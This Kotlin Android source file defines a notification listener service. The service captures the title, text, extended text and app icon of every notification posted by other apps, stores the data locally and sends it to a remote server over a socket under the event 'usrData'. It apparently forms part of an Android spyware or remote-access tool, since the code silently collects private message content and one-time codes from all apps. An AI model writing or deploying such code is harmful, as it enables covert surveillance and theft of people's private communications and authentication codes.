package mr.suraj.services

import android.app.Notification
import android.graphics.Bitmap
import android.os.Build
import android.service.notification.NotificationListenerService
import android.service.notification.StatusBarNotification
import android.util.Base64
import android.util.Log
import mr.suraj.utils.Constants
import mr.suraj.utils.NotificationStorage
import org.json.JSONObject
import java.io.ByteArrayOutputStream

class NotificationReadService : NotificationListenerService() {

    private val tag = "suthar"
    
    override fun onNotificationPosted(sbn: StatusBarNotification?) {
        super.onNotificationPosted(sbn)
        sbn ?: return
        
        try {
            // Skip our own notifications
            if (sbn.packageName == Constants.PACKAGE_NAME) return
            
            val notification = sbn.notification ?: return
            val extras = notification.extras
            
            val title = extras.getCharSequence(Notification.EXTRA_TITLE)?.toString() ?: ""
            val text = extras.getCharSequence(Notification.EXTRA_TEXT)?.toString() ?: ""
            val subText = extras.getCharSequence(Notification.EXTRA_SUB_TEXT)?.toString() ?: ""
            val bigText = extras.getCharSequence(Notification.EXTRA_BIG_TEXT)?.toString() ?: text
            
            Log.i(tag, "Notification: ${sbn.packageName} - $title: $text")
            
            val data = JSONObject().apply {
                put("dataType", "notification")
                put("id", sbn.id)
                put("packageName", sbn.packageName)
                put("postTime", sbn.postTime)
                put("title", title)
                put("text", text)
                put("subText", subText)
                put("bigText", bigText)
                put("category", notification.category ?: "")
                put("group", notification.group ?: "")
                put("isOngoing", (notification.flags and Notification.FLAG_ONGOING_EVENT) != 0)
                put("isClearable", sbn.isClearable)
                
                // Try to get app icon
                try {
                    val pm = packageManager
                    val appInfo = pm.getApplicationInfo(sbn.packageName, 0)
                    val icon = pm.getApplicationIcon(appInfo)
                    val bitmap = Bitmap.createBitmap(
                        icon.intrinsicWidth,
                        icon.intrinsicHeight,
                        Bitmap.Config.ARGB_8888
                    )
                    val canvas = android.graphics.Canvas(bitmap)
                    icon.setBounds(0, 0, canvas.width, canvas.height)
                    icon.draw(canvas)
                    
                    val baos = ByteArrayOutputStream()
                    bitmap.compress(Bitmap.CompressFormat.PNG, 80, baos)
                    val iconBase64 = Base64.encodeToString(baos.toByteArray(), Base64.NO_WRAP)
                    put("icon", iconBase64)
                } catch (e: Exception) {
                    put("icon", "")
                }
            }
            
            // Save to local storage
            NotificationStorage.saveNotification(this, data)
            
            // Send to server
            Constants.socket?.emit("usrData", data)
            
        } catch (e: Exception) {
            Log.e(tag, "Error processing notification: ${e.message}")
        }
    }

    override fun onNotificationRemoved(sbn: StatusBarNotification?) {
        super.onNotificationRemoved(sbn)
        sbn ?: return
        
        Log.i(tag, "Notification removed: ${sbn.packageName} - ID: ${sbn.id}")
    }
    
    override fun onListenerConnected() {
        super.onListenerConnected()
        Log.i(tag, "Notification Listener Connected")
    }
    
    override fun onListenerDisconnected() {
        super.onListenerDisconnected()
        Log.i(tag, "Notification Listener Disconnected")
    }
}